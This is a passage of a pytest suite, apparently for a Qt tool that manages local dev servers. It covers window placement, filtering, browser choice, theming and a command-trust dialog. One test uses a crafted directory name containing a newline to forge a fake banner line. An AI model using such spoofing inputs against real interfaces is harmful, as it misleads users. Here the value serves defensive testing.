    size is stored either way: it is the half Wayland can answer.
    """
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(960, 470)
    qtbot.wait(1)

    window.close()

    ((rect, _maximized, position_known),) = stored
    assert not position_known, "a Wayland session cannot know where it is"
    assert rect is not None
    assert (rect.width, rect.height) == (960, 470), "the size is still knowable"


def test_a_position_in_the_file_is_still_restored_under_wayland(
    qtbot, built, big_screen
) -> None:
    """Placement and reading are different problems, and only one of them is
    refused.

    So a position recorded under X11, or typed into the hand-editable file, is
    honoured on a Wayland session even though that session could never have
    written it. Losing that would make the stored coordinates useless to the
    very users ADR-0007's KWin path was built for.
    """
    asked: list[Rect] = []
    geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )

    assert [(rect.x, rect.y) for rect in asked] == [(100, 200)]


def test_a_window_already_exposed_restores_without_waiting_for_an_expose(
    qtbot, built, big_screen
) -> None:
    """The fallback branch in `showEvent`, which no ordinary show reaches.

    A window is not exposed while its own `showEvent` is still running, so the
    event filter is what fires in practice. The branch exists because a
    platform that had already presented the surface would otherwise wait for
    an Expose that is never coming again — and the symptom would be a position
    that is silently never restored, which is the whole failure mode ADR-0007
    is about.

    Driven by re-arming the guard on a window that IS exposed, because there
    is no way to ask Qt to deliver the events in the other order. Found by a
    mutation that survived the suite on 2026-08-21.
    """
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(60, 70),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )
    assert window.windowHandle().isExposed(), "the fixture must leave it exposed"
    asked.clear()

    window._geometry_restored = False
    window.showEvent(QShowEvent())
    qtbot.wait(1)

    assert [(rect.x, rect.y) for rect in asked] == [(60, 70)]


# --- LWSM-1156: Enter in the filter box jumps to the first remaining row ------
#
# `keyboard_window` and `shown_names` are LWSM-1040's, reused rather than
# rebuilt: three rows wherever a test counts them, and `show=True` only where
# `hasFocus` is asserted, which needs an ACTIVE window. The digit-into-the-box
# case already has a test up there — this item adds a second reason for the
# window and the filter to disagree about a key, not a second copy of it.


def test_enter_in_the_filter_box_focuses_the_first_remaining_row(qtbot, built) -> None:
    """The keystroke the item exists to save (LWSM-1156).

    After `/` and typing, the caret is in the filter box and reaching the
    narrowed list needed a Tab. The app was fully keyboard-operable without
    this — a keystroke saved, not a gap closed, which is why it was out of
    LWSM-1040's filed scope.

    Filtered to the SECOND of three, so a handler that focuses row zero of the
    unfiltered list rather than the first row still showing fails here. That
    distinction is the whole behaviour, and against an unfiltered list the two
    are the same widget.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)

    qtbot.keyClicks(window._filter, "bet")
    qtbot.keyClick(window._filter, Qt.Key.Key_Return)

    assert shown_names(window) == ["beta"], "the filter must have narrowed first"
    focused = [row for row in window._ordered_rows() if row.hasFocus()]
    assert [row._name.text() for row in focused] == ["beta"]


def test_enter_on_a_filter_matching_nothing_does_not_move_focus(qtbot, built) -> None:
    """The edge case the bullet names by name: an empty result set.

    Enter with no remaining rows does nothing and must not move focus or
    raise. Somewhere arbitrary would be worse than leaving the caret where the
    user is typing — a filter matching nothing is the normal state halfway
    through a word.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)

    qtbot.keyClicks(window._filter, "no-such-project")
    qtbot.keyClick(window._filter, Qt.Key.Key_Return)

    assert shown_names(window) == []
    assert window._filter.hasFocus(), "the caret must stay where the user is typing"


def test_enter_on_a_row_still_clicks_that_row_button(qtbot, built) -> None:
    """The meaning LWSM-1156 must NOT change.

    Two Enters now live in one window: this one clicks the focused row's
    enabled button (LWSM-1040), and the filter box's jumps to the first match.
    Qt's propagation separates them — a `QLineEdit` consumes Return and emits
    `returnPressed`, so the key never reaches a row — and neither handler names
    the other. This is what fails if someone ever "fixes" that with a guard.
    """
    window, controller = keyboard_window(
        qtbot, built, ["alpha", "beta", "gamma"], show=True
    )
    row = window._ordered_rows()[1]
    row.setFocus()
    qtbot.waitUntil(row.hasFocus, timeout=2000)
    started: list[str] = []
    controller.start_project = lambda path: started.append(path.name)

    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert started == ["beta"], "Enter on a row must still drive that row's button"


# --- LWSM-1187: a browser per project -----------------------------------------


def test_opening_with_an_uninstalled_browser_says_so(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1055's third acceptance criterion, which LWSM-1187 first missed.

    "a browser since uninstalled falls back to the default with a visible
    message rather than failing silently". The picker already reads "Auto"
    in this state, and that is NOT the message: it is indistinguishable
    from a project nobody ever chose one for.
    """
    opened: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "uninstalled.desktop")]
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" in message_of(window)


def test_opening_with_no_browser_chosen_says_nothing(qtbot, built, tmp_path) -> None:
    """The other half, and the one that keeps the message meaningful.

    A project that never had a choice is the common case. Announcing the
    fallback there would put a notice under every ordinary Open, and a message
    everybody learns to ignore is worth nothing when it is true.
    """
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    window._open_url = lambda url: True

    window._open_project(controller.records()[0].path)

    assert "not installed" not in message_of(window)


def test_choosing_a_browser_writes_it_to_the_registry(qtbot, built, tmp_path) -> None:
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    box = row_named(window, "a").browser_box
    box.setCurrentIndex(box.findData("firefox.desktop"))

    assert [r.browser for _path, records, _load in saves for r in records] == [
        "firefox.desktop"
    ]
    assert controller.records()[0].browser == "firefox.desktop"


def test_choosing_the_default_again_stores_none_rather_than_an_empty_string(
    qtbot, built, tmp_path
) -> None:
    """One spelling of "no preference" in the file, so `by_id` has one case."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "firefox.desktop")], saves
    )
    row_named(window, "a").browser_box.setCurrentIndex(0)

    assert controller.records()[0].browser is None


def test_open_launches_the_chosen_browser_and_not_the_desktop_default(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Driven through `_open_project` rather than the button.

    The button's wiring is pinned by the existing Open tests; what is new here
    is which of the two routes `_open_project` takes, and enabling the button
    needs a bound port and a supervised child this fixture has no reason to
    build.
    """
    launched: list = []
    fell_back: list = []
    monkeypatch.setattr(
        mainwindow.browsers,
        "open_url",
        lambda browser, url: launched.append((browser.entry_id, url)),
    )
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    window._open_url = lambda url: fell_back.append(url) or True

    window._open_project(controller.records()[0].path)

    assert launched == [("brave.desktop", "http://localhost:3000/")]
    assert fell_back == [], "the desktop default must not also be consulted"


def test_a_chosen_browser_gets_the_address_as_it_was_encoded(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1640 (7.6). `QUrl.toString` decodes: a `%20` reached the browser as
    a bare space, while the desktop's default got the address whole."""
    launched: list[str] = []
    monkeypatch.setattr(
        mainwindow.browsers, "open_url", lambda _browser, url: launched.append(url)
    )
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    path = controller.records()[0].path
    address = "http://localhost:3000/a%20b?t=%C3%A9"

    window._open_in_browser(path, controller.row(path), QUrl(address))

    assert launched == [address]


def test_open_falls_back_to_the_desktop_default_when_nothing_is_chosen(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    launched: list = []
    opened: list = []
    monkeypatch.setattr(
        mainwindow.browsers, "open_url", lambda b, u: launched.append(u)
    )
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    assert opened == ["http://localhost:3000/"]
    assert launched == []


def test_a_browser_that_fails_to_launch_is_reported_not_silent(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Silence here looks exactly like a browser that opened behind the window."""

    def boom(browser, url):
        raise mainwindow.browsers.BrowserError("no such binary")

    monkeypatch.setattr(mainwindow.browsers, "open_url", boom)
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "firefox.desktop")]
    )

    window._open_project(controller.records()[0].path)

    assert "Could not open a browser" in row_error(window, Path("/srv/a"))


# --- LWSM-1244: Follow system -------------------------------------------------


def test_follow_system_saves_the_rule_and_not_the_palette_it_resolved_to(
    qtbot, built
) -> None:
    """The whole point of the feature, and the one way to lose it silently.

    Saving `ledger` here would look right on screen and be a different setting:
    the next launch would open light on a desktop that had since gone dark,
    and the user would have no way to tell the rule had been converted into a
    fixed choice behind them."""
    saved: list[str] = []
    window = themed_window(qtbot, built, saved.append, dark=False)

    window._theme_actions[FOLLOW_SYSTEM].trigger()

    assert saved == [FOLLOW_SYSTEM]
    assert window._theme is THEMES["ledger"]


def test_follow_system_opens_the_palette_the_desktop_asks_for(qtbot, built) -> None:
    """At construction, not only on a later switch: a window restoring
    `follow-system` from settings.json is handed the id and the default
    palette, and must paint the resolved one before it is ever shown."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=False)

    assert window._theme_id == FOLLOW_SYSTEM
    assert window._theme is THEMES["ledger"]
    for row in rows_of(window):
        assert row._theme is THEMES["ledger"], "the resolve did not reach the rows"


def test_a_high_contrast_desktop_opens_an_assistive_palette(qtbot, built) -> None:
    """The user story the item was filed for: someone who has already told
    their desktop they need contrast should not have to tell this app too."""
    window = themed_window(
        qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True, high_contrast=True
    )

    assert window._theme is THEMES["highcontrast-dark"]
    assert window._theme.high_contrast


def test_follow_system_tracks_the_desktop_flipping_to_light(qtbot, built) -> None:
    """Driven through the slot rather than through Qt, because the offscreen
    platform IGNORES `QStyleHints.setColorScheme` — measured: the value stays
    `Unknown` and `colorSchemeChanged` never fires. So this asserts what the
    slot does; that the slot is CONNECTED is asserted separately below."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    assert window._theme is THEMES["midnight"]

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["ledger"]
    assert window._theme_id == FOLLOW_SYSTEM, "the rule must survive the re-resolve"
    for row in rows_of(window):
        assert row._theme is THEMES["ledger"]


def test_the_desktop_flipping_does_not_rewrite_the_stored_theme(qtbot, built) -> None:
    """The stored id is `follow-system` before and after, so there is nothing
    to save. Saving anyway rewrote settings.json on every flip, and a file
    with one bad field put a "theme could not be saved" banner up each time."""
    saved: list[str] = []
    window = themed_window(
        qtbot, built, saved.append, theme_id=FOLLOW_SYSTEM, dark=True
    )

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["ledger"]
    assert saved == []


def test_the_desktop_signal_is_actually_connected_to_that_slot(qtbot, built) -> None:
    """The test above drives the slot directly, so on its own it would pass
    against a window that never subscribed to anything — the shape LWSM-1136
    shipped behind, where a mechanism was correct, tested, and called by
    nothing. This asserts the wiring instead of the behaviour."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    hints = QApplication.instance().styleHints()

    window._read_dark = lambda: False
    hints.colorSchemeChanged.emit(Qt.ColorScheme.Light)

    assert window._theme is THEMES["ledger"]


def test_a_hand_picked_palette_ignores_the_desktop_changing(qtbot, built) -> None:
    """Choosing Midnight outright is a statement about the app, not about the
    desktop. Without the guard the re-resolve would overwrite it and there
    would be no way to keep a dark app on a light desktop."""
    window = themed_window(qtbot, built, dark=True)
    window._theme_actions["midnight"].trigger()

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["midnight"]
    assert window._theme_id == "midnight"


def test_a_hand_picked_palette_never_pays_for_the_contrast_read(qtbot, built) -> None:
    """`read_high_contrast` spawns `dbus-send` with a three-second bound, on
    the GUI thread. A user who picked a palette by hand must not wait on a
    question that cannot change their answer."""
    reads: list[int] = []
    window = themed_window(qtbot, built)
    window._read_high_contrast = lambda: reads.append(1) or False

    for name in ("midnight", "ledger", "highcontrast-dark"):
        window._theme_actions[name].trigger()

    assert reads == []


def test_the_contrast_preference_is_read_once_and_kept(qtbot, built) -> None:
    """Once per window, not once per resolve: the desktop flipping light/dark
    is free to track and this is not, so re-reading it here would put a
    three-second bound on the GUI thread every time dark mode toggled."""
    reads: list[int] = []
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    window._high_contrast = None
    window._read_high_contrast = lambda: reads.append(1) or False

    for dark in (False, True, False):
        window._read_dark = lambda dark=dark: dark
        window._on_color_scheme_changed()

    assert len(reads) == 1


def test_a_contrast_read_that_timed_out_is_asked_once_more(
    qtbot, built, monkeypatch
) -> None:
    """A timeout is not "no preference" (review-code 2026-11-04 L10-M2).

    The settings portal is started on demand, and at login that start has
    measured 1.4 to 2.2 s here against a 3 s bound. Kept as False for the
    window's life, one slow start denied the high-contrast palette to the
    user who asked their desktop for it, for the whole session. The window
    asks once more shortly after, and only once: a resolution while that
    retry is pending must not put another three-second read on the GUI
    thread.
    """
    monkeypatch.setattr(mainwindow, "CONTRAST_RETRY_MS", 10, raising=False)
    answers = iter([None, True])
    reads: list[int] = []

    def read() -> bool | None:
        reads.append(1)
        return next(answers)

    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    window._high_contrast = None
    window._read_high_contrast = read

    window.set_theme(FOLLOW_SYSTEM, save=False)
    assert window._theme is THEMES["midnight"]
    window._on_color_scheme_changed()
    assert len(reads) == 1

    qtbot.waitUntil(lambda: window._theme is THEMES["highcontrast-dark"], timeout=2000)
    window._on_color_scheme_changed()
    assert len(reads) == 2


# --- LWSM-1297: a disabled control says why ----------------------------------


@pytest.mark.parametrize(
    "act",
    [
        lambda w, p: w._report_done(p, "start"),
        lambda w, p: w._open_project(p),
        lambda w, p: w.set_project_hidden(p, True),
        lambda w, p: w.set_project_health_check(p, True),
        lambda w, p: w.set_project_browser(p, "firefox.desktop"),
        # LWSM-1470: "%1 checks %2" took the record's name raw.
        lambda w, p: (
            setattr(w, "_ask_health_page", lambda *_a: "/up"),
            w.change_health_page(p),
        ),
        lambda w, p: w._ask_to_trust(p, types.SimpleNamespace(resolved=None, argv=())),
        lambda w, p: (
            setattr(w, "_confirm", lambda *_a: False),
            w._ask_to_trust(p, types.SimpleNamespace(resolved=p / "start.sh", argv=())),
        ),
    ],
    ids=[
        "done",
        "no port",
        "hidden",
        "health",
        "browser",
        "health page",
        "no launcher",
        "declined",
    ],
)
def test_a_project_name_reaches_a_message_through_display_text(
    qtbot, built, tmp_path, act
) -> None:
    """review-code 2026-10-08 L07-L1: these banners took the raw directory or
    record name, where their siblings use `display_text` — `projects.json` is
    hand-editable and a directory name may hold a newline, which split the
    banner into a forged second line."""
    forged = "evil\nAll projects saved"
    window, _ = browser_window(qtbot, built, tmp_path, [record(forged, None)])
    path = Path(f"/srv/{forged}")

    act(window, path)

    message = message_of(window) or row_error(window, path)
    assert message, "precondition: the action reported something"
    assert "\n" not in message, f"a raw name reached the banner: {message!r}"
    assert "\ufffd" in message, message


def test_a_verb_with_no_sentence_never_reaches_the_banner(
    qtbot, built, tmp_path, caplog
) -> None:
    """LWSM-1472: the fallback filled "%1: %2 finished" with the internal verb,
    a word no translator can reach. Only start, stop and restart arrive today,
    so this drives the fallback directly."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("web", None)])

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._report_done(Path("/srv/web"), "daemon-reload")

    message = message_of(window)
    assert "web" in message, message
    assert "daemon-reload" not in message, message
    assert "daemon-reload" in caplog.text, "the unknown verb left no log record"


# --- LWSM-1295: our own server while the socket table cannot be read ---------


class OutageProbe(FakeProbe):
    """`FakeProbe` that fails every snapshot once `down` is set."""

    down = False

    def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
        if self.down:
            raise ProbeError("socket table unavailable")
        return super().snapshot(sockets)


def outage_window(qtbot, built, asked: list) -> MainWindow:
    """One server this manager started, after the socket table became unreadable.

    The first poll sees our child holding the port; the second fails, which
    drops `managed` (LWSM-1231) while the status stays `running` (INV-4b).
    """
    probe = OutageProbe(5005)
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005)],
        probe,
        [],
        disclose=lambda path, holder: asked.append(path) or True,
    )
    probe.down = True
    controller = window._controller
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    view = controller.rows()[0]
    assert view.status is ProjectStatus.RUNNING and not view.managed, (
        "precondition: the outage held the status and dropped ownership"
    )
    return window


@pytest.mark.parametrize("button_name", ["stop_button", "restart_button"])
def test_our_own_server_is_stopped_without_a_disclosure_during_an_outage(
    qtbot, built, button_name
) -> None:
    """Stop and Restart act on our own child whenever the supervisor holds one
    (`ProjectController.stop_project`), so the stranger's-server disclosure
    has nothing to disclose. During an outage it fired anyway, describing a
    holder it could not name, on a server this app started (LWSM-1295).

    Open is the control in the same row that must still ask: it needs to know
    who holds the PORT, which only the socket table answers (ADR-0004). It is
    asserted here so a fix that drops the dialog everywhere fails this test.

    Dies on `_may_act_on` ignoring `RowView.supervised`.
    """
    asked: list = []
    window = outage_window(qtbot, built, asked)
    controller = window._controller
    calls: list = []
    controller.stop_project = lambda path, **kw: calls.append(path)
    controller.restart_project = lambda path, **kw: calls.append(path)
    row = rows_of(window)[0]

    getattr(row, button_name).click()

    assert asked == [], f"{button_name} disclosed a server this manager started"
    assert calls == [Path("/srv/ours")]

    row.open_button.click()
    assert asked == [Path("/srv/ours")], (
        "Open went ahead without knowing who holds the port"
    )


def test_our_own_server_is_not_called_a_strangers_during_an_outage(
    qtbot, built
) -> None:
    """The tooltip said "this manager did not start it" on every control of a
    server it did start, once an outage dropped `managed` (LWSM-1295).

    Stop and Restart say nothing, as on any server of ours. Open still warns,
    because it still asks, but with a sentence that is true.

    Dies on the tooltip reading `managed` alone.
    """
    window = outage_window(qtbot, built, [])
    row = rows_of(window)[0]

    assert row.stop_button.toolTip() == ""
    assert row.restart_button.toolTip() == ""
    tip = row.open_button.toolTip()
    assert tip, "Open asks before acting, so it should say so"
    assert "did not start" not in tip, f"Open's tooltip is untrue: {tip!r}"


def test_centre_on_screen_asks_kwin_for_the_usable_area(qtbot, built) -> None:
    """Centring must reach the compositor as a CENTRING request, not a position.

    The seam is what this asserts, because the difference is invisible in the
    rectangle: `centre_on_screen` computes a spot either way, and on Wayland
    that spot is centred on the whole screen — `availableGeometry()` there
    reports no work area (measured 2026-09-06, 3840x2160 against xcb's
    3840x2114). Only the flag tells `place_window` to let KWin decide.

    Restoring a remembered position must NOT carry it, or an absolute
    coordinate the user chose would be re-centred away.
    """
    flags: list[object] = []

    def spy(target, **kwargs):
        flags.append(kwargs.get("centre"))
        return target

    window = geometry_window(qtbot, built, two_rows(), place=spy)
    flags.clear()

    window.centre_on_screen()

    assert flags == [True], f"centring did not ask KWin to place it: {flags}"


def test_a_browser_whose_entry_could_not_be_read_is_not_called_uninstalled(
    qtbot, built, tmp_path
) -> None:
    """Two routes reach `by_id` returning None, and they need different words.

    The browser may be absent, or it may be installed with a desktop entry
    this app could not parse. Both fall back to the default, and the second
    was being told "not installed" — sending the user to reinstall something
    that is already there (LWSM-1250).

    Driven through the `refused` set the scan now carries, which is the only
    thing that distinguishes them at the point the message is written.
    """
    opened: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [with_browser("a", 3000, "broken.desktop")],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=BROWSERS,
        browsers_refused=frozenset({"broken.desktop"}),
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    message = message_of(window)
    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" not in message, message
    assert "could not be read" in message


def test_a_browser_the_cut_short_scan_never_reached_is_not_called_uninstalled(
    qtbot, built, tmp_path
) -> None:
    """A third route to `by_id` returning None (LWSM-1340).

    The browser scan stops at its time budget or entry cap, and an id it never
    reached is not evidence the browser is gone. Saying "not installed" there
    sends the user to reinstall something that may well be on the machine.
    """
    opened: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [with_browser("a", 3000, "unreached.desktop")],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=BROWSERS,
        browsers_complete=False,
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    message = message_of(window)
    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" not in message, message
    assert "cut short" in message, message


@pytest.mark.parametrize("complete", [True, False])
def test_a_browser_list_cut_short_is_said_when_the_window_opens(
    qtbot, built, tmp_path, complete: bool
) -> None:
    """LWSM-1672. A missing browser had no reason until Open needed that one."""
    window, _ = rescan_window(
        qtbot,
        built,
        [record("a", 3000)],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=BROWSERS,
        browsers_complete=complete,
    )

    assert ("some may be missing" in message_of(window)) is not complete


# --- LWSM-1261: the trust dialog must show what will actually run -------------


class Refusal:
    """A `LauncherUntrusted`-shaped refusal, carrying what the dialog reads."""

    def __init__(
        self,
        resolved=None,
        argv=(),
        fingerprint="fp",
        npm_shown=(),
        port=None,
        compose_files=(),
        changed=False,
    ) -> None:
        self.changed = changed
        self.compose_files = compose_files
        self.port = port
        self.resolved = resolved
        self.argv = argv
        self.fingerprint = fingerprint
        self.npm_shown = npm_shown


def trust_window(qtbot, built, confirm):
    """A window whose trust dialog is a spy.

    No window test exercised this path before LWSM-1261, which is the reason a
    dialog that renders nothing survived every gate.
    """
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        confirm=confirm,
        disclose=lambda path, holder: True,
    )
    qtbot.addWidget(window)
    return window, controller


def test_the_trust_dialog_shows_a_long_argument_whole(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1613 (review row 13.1). ADR-0003 asks for the exact argv, and
    `quoted` cut each argument at 120 characters. An `npm run` script name
    comes from a scanned `package.json`, so its tail could differ unseen
    from what the yes was bound to.

    Dies on clipping."""
    window, _ = window_for(qtbot, built, [record("a", 3000)], FakeProbe())
    name = "build-" + "x" * 200 + "-and-deploy"

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "/srv/a/package.json",
        ("npm", "run", name),
    )

    assert repr(name) in text


def test_the_trust_dialog_quotes_each_argument(qtbot, built, monkeypatch) -> None:
    """ADR-0003: the confirmation is security theatre unless it shows what runs.

    `" ".join(argv)` renders `["./s.sh", "a b"]` and `["./s.sh", "a", "b"]`
    identically, in the one dialog whose whole job is not misrepresenting a
    command (LWSM-1282). `configfile.quoted` is already this project's answer
    for an attacker-editable value reaching the UI, and applying it per argument
    keeps the two apart.
    """
    window, _ = window_for(qtbot, built, [record("a", 3000)], FakeProbe())
    shown = (Path("/srv/a"), "/srv/a/s.sh")

    one = trust_text(window, monkeypatch, *shown, ("./s.sh", "a b"))
    two = trust_text(window, monkeypatch, *shown, ("./s.sh", "a", "b"))

    assert one != two, (
        "one argument containing a space renders identically to two arguments; "
        "the dialog cannot be trusted to show what will actually run"
    )


def test_the_jump_shortcut_works_where_digits_are_shifted(qtbot, built) -> None:
    """AZERTY and several QWERTZ layouts put the digits on the shifted row.

    The shortcut required `NoModifier`, so `Key_1` arriving with
    `ShiftModifier` — which is how those layouts deliver a 1 — never matched and
    the feature was silently unavailable to those users (LWSM-1282). Tab still
    reaches every row, so it was never a `§ 2.1.1` failure; it was a feature
    that did not exist for them.

    Matching `event.text()` is right on every layout without enumerating any,
    which is why the fix is not a list of modifiers per keyboard.
    """
    window, _ = window_for(
        qtbot, built, [record("a", 3000), record("b", 3001)], FakeProbe()
    )
    with qtbot.waitExposed(window):
        window.show()

    qtbot.keyClick(window, Qt.Key.Key_2, Qt.KeyboardModifier.ShiftModifier)

    assert rows_of(window)[1].hasFocus(), (
        "a shifted digit did not reach the jump shortcut, so the feature is "
        "unavailable on any layout whose digits are shifted"
    )


def test_a_jump_key_with_control_held_is_left_alone(qtbot, built) -> None:
    """The counterpart, or the fix above reads as accepting every modifier.

    Ctrl and Alt are real shortcut space and Qt does hand `text()` back for some
    of those combinations, so allowing Shift must not mean allowing everything.
    Without this the fix could be "match the character, ignore modifiers", which
    would take Ctrl+1 away from anything that wanted it.
    """
    window, _ = window_for(
        qtbot, built, [record("a", 3000), record("b", 3001)], FakeProbe()
    )
    with qtbot.waitExposed(window):
        window.show()
    window._filter.clearFocus()

    qtbot.keyClick(window, Qt.Key.Key_2, Qt.KeyboardModifier.ControlModifier)

    assert not rows_of(window)[1].hasFocus(), "Ctrl+2 was swallowed by the jump"


def test_hiding_a_project_applies_without_a_rescan_context(qtbot, built) -> None:
    """A window with no rescan context changed nothing and reported success.

    `_write_records` returned at `if self._rescan is None` — BEFORE
    `set_records` — so hiding a project or choosing its browser was a no-op that
    handed back the success message anyway (LWSM-1282). Only the SAVE needs the
    registry file (`ProjectsFile` since LWSM-1358); the in-memory update never
    did.

    Same family as LWSM-1136 and the `semgrep` note in CLAUDE.md: a mechanism
    that did nothing is indistinguishable from one that found nothing to do.
    """
    records = [record("a", 3000), record("b", 3001)]
    window, controller = window_for(qtbot, built, records, FakeProbe())
    assert window._rescan is None, "this fixture must have no rescan context"

    window.set_project_hidden(records[0].path, True)

    assert [r.hidden for r in controller.records()] == [True, False], (
        "the hide was reported as done and never reached the controller"
    )


def test_the_trust_dialog_shows_the_launcher_when_the_argv_is_empty(
    qtbot, built
) -> None:
    """ADR-0003: "the confirmation is not security theatre only if it shows what
    will actually run".

    `str(resolved or argv[0] if argv else "")` parses as
    `(resolved or argv[0]) if argv else ""`, because a conditional expression
    binds looser than `or` — so an empty argv discards a resolved path the app
    already knows and the dialog reads "This will execute:" followed by nothing.
    """
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(resolved) or False,
    )

    window._ask_to_trust(Path("/srv/a"), Refusal(resolved=Path("/srv/a/start.sh")))

    assert shown == ["/srv/a/start.sh"], (
        "the dialog discarded a launcher path the app already had"
    )


def test_the_trust_prompt_is_handed_the_npm_material(qtbot, built) -> None:
    """LWSM-1365: `_ask_to_trust` passes the refusal's scripts to the dialog."""
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(npm_shown) or False,
    )
    material = (("dev", "vite"),)

    window._ask_to_trust(
        Path("/srv/a"), Refusal(argv=("npm", "run", "dev"), npm_shown=material)
    )

    assert shown == [material]


def test_the_trust_prompt_is_handed_the_users_port(qtbot, built) -> None:
    """LWSM-1628 § 4.1, for Start, Restart and every retry: all raise it here."""
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(port) or False,
    )

    window._ask_to_trust(
        Path("/srv/a"), Refusal(argv=("php", "-S", "localhost:8080"), port=8123)
    )

    assert shown == [8123]


@pytest.mark.parametrize(
    ("ports", "said"), [((), "a was not started"), ((5005,), "a was not restarted")]
)
def test_a_no_says_what_did_not_happen(qtbot, built, ports, said: str) -> None:
    """A Restart asks while the server still runs, which "not started" denied."""
    window = opening_window(
        qtbot, built, [record("a", 5005)], FakeProbe(*ports), [], managed=[]
    )
    window._confirm = lambda *_args: False

    window._ask_to_trust(Path("/srv/a"), Refusal(resolved=Path("/srv/a/s.sh")))

    assert said in unmarked(message_of(window))


def test_the_trust_question_says_whether_what_runs_has_changed(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1636. It said "has not been run from here before" of a project the
    user had already said yes to. From the refusal to the words, both ways."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/a")

    def asked(changed: bool) -> str:
        refusal = Refusal(resolved=path / "s.sh", argv=("./s.sh",), changed=changed)
        dialog = asked_dialog(
            monkeypatch, lambda: window._ask_to_trust(path, refusal) is not None
        )
        return dialog.heading.text()

    assert "has changed since you last said yes" in asked(True)
    assert "changed" not in asked(False)


def test_what_will_run_comes_before_the_project_in_a_question(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1636. A long folder name came first and pushed the command down.
    The name's end shows, for two may differ only there."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv") / ("n" * 200 + "-the-end")
    script = (("dev", "vite"),)

    texts = [
        trust_text(window, monkeypatch, path, "npm", ("npm", "run", "dev"), script),
        asked_dialog(
            monkeypatch, lambda: window._confirm_command_dialog(path, ("vite",))
        ).view.toPlainText(),
    ]

    for text in texts:
        assert text.index("vite") < text.index("Project:")
        name = text.partition("Project:\n")[2].partition("\n")[0]
        assert len(name) < 100 and name.endswith("-the-end"), name


def test_an_unsaved_yes_to_a_start_is_said_where_the_start_leaves_it(
    qtbot, built
) -> None:
    """LWSM-1636. On the row it went as soon as the start changed the state."""
    window, controller = trust_window(qtbot, built, lambda *_: True)
    controller.confirm_and_start = lambda path, fingerprint: "No space left"

    window._ask_to_trust(Path("/srv/a"), Refusal(resolved=Path("/srv/a/s.sh")))

    said = message_of(window)
